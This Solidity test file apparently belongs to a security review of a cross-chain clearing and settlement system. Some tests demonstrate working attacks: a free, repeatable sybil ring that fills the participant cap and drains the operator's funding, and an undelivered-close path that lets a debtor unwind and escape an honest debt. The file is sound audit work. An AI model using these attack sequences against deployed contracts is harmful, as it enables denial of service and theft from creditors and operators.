// SPDX-License-Identifier: MIT
pragma solidity ^0.8.29;

import { IPayable } from "@reactive/src/interfaces/IPayable.sol";
import { Vm } from "forge-std/Vm.sol";
import { IReactive } from "@reactive/src/interfaces/IReactive.sol";
import { ObligationLedger } from "../../src/clearing/ObligationLedger.sol";
import { ClearingEngine } from "../../src/clearing/ClearingEngine.sol";
import { SettlementVault } from "../../src/clearing/SettlementVault.sol";
import { ICollateralVault } from "../../src/clearing/ISettlementVault.sol";
import { IERC20Minimal } from "../../src/interfaces/IERC20Minimal.sol";
import { OmniTest } from "../utils/OmniHarness.sol";
import { MockToken } from "../mocks/Tokens.sol";

/// @notice Independent review of the clearing lock model. A `test_R##_*` test passes when the issue EXISTS.
///         A `test_refuted_*` test passes when a suspected issue is ABSENT.
contract ClearingReview is OmniTest {
    uint256 internal constant MAX_PARTICIPANTS = 8;
    uint256 internal constant MAX_OBLIGATIONS = 16;
    uint64 internal constant TIMEOUT = 1 hours;

    MockToken internal token;
    address internal clearer = makeAddr("clearer");
    address internal A = makeAddr("A");
    address internal B = makeAddr("B");
    address internal C = makeAddr("C");

    struct Stack {
        ObligationLedger ledger;
        ClearingEngine engine;
        SettlementVault vault;
    }

    Stack internal s;

    function setUp() public override {
        super.setUp();
        token = new MockToken();
        s = _deploy(MAX_PARTICIPANTS, MAX_PARTICIPANTS);
        _fund(s, A, 500_000);
        _fund(s, B, 500_000);
        _fund(s, C, 500_000);
    }

    /// @dev Production order: ledger, engine at the predicted vault, vault, bindVault. MIN_AMOUNT = 1 as suggested.
    function _deploy(uint256 ledgerParts, uint256 engineParts) internal returns (Stack memory st) {
        st.ledger = new ObligationLedger(address(token), clearer, MAX_OBLIGATIONS, ledgerParts, 1);
        address predicted = vm.computeCreateAddress(address(this), vm.getNonce(address(this)) + 1);
        st.engine = new ClearingEngine{ value: 1 ether }(
            SEPOLIA, address(st.ledger), BASE_SEPOLIA, predicted, 600_000, engineParts
        );
        st.vault = new SettlementVault(
            IPayable(payable(address(proxy))),
            address(st.engine),
            IERC20Minimal(address(token)),
            address(st.ledger),
            TIMEOUT
        );
        require(address(st.vault) == predicted, "prediction");
        st.ledger.bindVault(ICollateralVault(address(st.vault)));
    }

    function _fund(Stack memory st, address who, uint256 amount) internal {
        token.mint(who, amount);
        vm.startPrank(who);
        token.approve(address(st.vault), type(uint256).max);
        st.vault.deposit(amount);
        vm.stopPrank();
    }

    function _register(Stack memory st, address debtor, address creditor, uint256 amount) internal {
        vm.recordLogs();
        vm.prank(debtor);
        st.ledger.register(creditor, amount);
        deliver(address(st.engine), _last(st));
    }

    function _close(Stack memory st) internal returns (IReactive.LogRecord memory r) {
        vm.recordLogs();
        vm.prank(clearer);
        st.ledger.requestClearing();
        r = _last(st);
    }

    function _last(Stack memory st) internal view returns (IReactive.LogRecord memory r) {
        Vm.Log[] memory logs = vm.getRecordedLogs();
        Vm.Log memory l = logs[logs.length - 1];
        r.chainId = SEPOLIA;
        r.contractAddress = address(st.ledger);
        r.topic0 = uint256(l.topics[0]);
        if (l.topics.length > 1) r.topic1 = uint256(l.topics[1]);
        if (l.topics.length > 2) r.topic2 = uint256(l.topics[2]);
        if (l.topics.length > 3) r.topic3 = uint256(l.topics[3]);
        r.data = l.data;
        r.opCode = l.topics.length;
        r.txHash = uint256(keccak256(abi.encode(l.data, block.number, gasleft())));
    }

    /// @dev Eight attacker-controlled addresses in a 1-unit ring: every one is a debtor and a creditor, positions net
    ///      to zero, so settlement returns every lock.
    function _ring(Stack memory st, uint256 salt) internal returns (address[8] memory m) {
        for (uint256 i; i < 8; ++i) {
            m[i] = address(uint160(uint256(keccak256(abi.encode("sybil", salt, i)))));
            if (st.vault.balanceOf(m[i]) == 0) _fund(st, m[i], 1);
        }
        for (uint256 i; i < 8; ++i) {
            _register(st, m[i], m[(i + 1) % 8], 1);
        }
    }

    /// @notice R-02: the residual C-02 griefing is free and repeatable, and it bills the operator. Eight sybils with one
    ///         token unit each fill the participant cap; every honest registration in the epoch reverts. Settlement
    ///         returns every lock, so the attack costs no tokens, while each epoch costs the engine 9 reactive
    ///         transactions and the vault one paid callback. With ENGINE_FUNDING = 0.5 REACT and about 143k gas per
    ///         registration react() at 112 gwei, about 31 registrations drain the engine (see R-02b for what that does).
    function test_R02_participantCapGriefIsFreeRepeatableAndBillsOperator() public {
        for (uint256 epoch; epoch < 3; ++epoch) {
            address[8] memory m = _ring(s, 0);
            assertEq(s.ledger.participantCount(epoch), MAX_PARTICIPANTS, "cap filled");
            vm.prank(A);
            vm.expectRevert(ObligationLedger.TooManyParticipants.selector);
            s.ledger.register(B, 100);

            deliver(address(s.engine), _close(s));
            pump();
            assertTrue(s.vault.settled(epoch));
            uint256 total;
            for (uint256 i; i < 8; ++i) {
                total += s.vault.balanceOf(m[i]);
                assertEq(s.vault.lockedOf(epoch, m[i]), 0);
            }
            assertEq(total, 8, "attacker keeps every unit: the grief costs no tokens");
        }
        assertEq(s.engine.seen(), 27, "27 billed reactive transactions on the engine");
        assertEq(system.requestCount(), 3, "3 billed settlement callbacks on the vault");
    }

    /// @notice R-02b: what a drained engine (or a lost callback, or a vault in debt) does to an honest debt. The engine
    ///         never processes the close, so after SETTLEMENT_TIMEOUT anyone unwinds: the debtor's lock comes back and
    ///         the creditor's claim is void. Draining the engine's REACT therefore lets a debtor escape what it owes,
    ///         which is the C-03 impact through a funding side door.
    function test_R02b_undeliveredCloseVoidsHonestDebtOnUnwind() public {
        _register(s, A, B, 100_000);
        IReactive.LogRecord memory closeLog = _close(s); // engine out of REACT: never delivered
        closeLog;
        vm.warp(block.timestamp + TIMEOUT);
        vm.prank(A);
        s.vault.unwind(0);
        assertEq(s.vault.balanceOf(A), 500_000, "debtor has everything back");
        assertEq(s.vault.balanceOf(B), 500_000, "creditor got nothing");
        vm.prank(A);
        s.vault.withdraw(500_000);

        // The engine is refunded later and the close finally arrives: the callback is ignored.
        deliver(address(s.engine), closeLog);
        pump();
        assertTrue(s.vault.unwound(0) && !s.vault.settled(0));
        assertEq(s.vault.balanceOf(B), 500_000, "still nothing");
    }

    /// @notice R-05 (Low, deploy footgun): the engine accepts maxParticipants 2..16 and the ledger 2..8, and nothing
    ///         checks they match (different chains). An engine cap below the ledger's fails every larger epoch: the
    ///         obligations are voided by the empty settlement.
    function test_R05_engineCapBelowLedgerCapFailsEpochsTheLedgerAccepted() public {
        Stack memory st = _deploy(8, 2);
        _fund(st, A, 1000);
        _fund(st, B, 1000);
        _register(st, A, B, 100);
        _register(st, B, C, 100); // 3 participants: fine for the ledger, over the engine's cap
        deliver(address(st.engine), _close(st));
        assertTrue(st.engine.failed(0), "epoch failed in the engine");
        pump();
        assertTrue(st.vault.settled(0));
        assertEq(st.vault.balanceOf(C), 0, "C's claim voided");
        assertEq(st.vault.balanceOf(A), 1000, "A paid nothing");
    }

    /// @notice Refuted: a late settlement after an unwind, or an unwind after settlement, cannot pay twice; and a
    ///         payload asking a payer for more than its lock moves nothing.
    function test_refuted_unwindAndCallbackCannotBothPay() public {
        _register(s, A, B, 100);
        _register(s, B, C, 30);
        deliver(address(s.engine), _close(s));
        pump();
        assertTrue(s.vault.settled(0));
        vm.warp(block.timestamp + TIMEOUT);
        vm.expectRevert(abi.encodeWithSelector(SettlementVault.AlreadyFinal.selector, uint256(0)));
        s.vault.unwind(0);
        assertEq(s.vault.balanceOf(A) + s.vault.balanceOf(B) + s.vault.balanceOf(C), 1_500_000);
        assertEq(token.balanceOf(address(s.vault)), 1_500_000);
    }

    /// @notice Refuted: locked collateral cannot be withdrawn, and a debtor cannot lock another account's balance.
    function test_refuted_lockedFundsNotWithdrawableAndOnlyOwnLock() public {
        _register(s, A, B, 400_000);
        assertEq(s.vault.lockedOf(0, A), 400_000);
        vm.prank(A);
        vm.expectRevert(SettlementVault.InsufficientBalance.selector);
        s.vault.withdraw(100_001);
        assertEq(s.vault.lockedOf(0, B), 0, "creditor's funds untouched");
        vm.prank(A);
        vm.expectRevert(abi.encodeWithSelector(SettlementVault.NotLedger.selector, A));
        s.vault.lock(0, B, 1);
    }
}
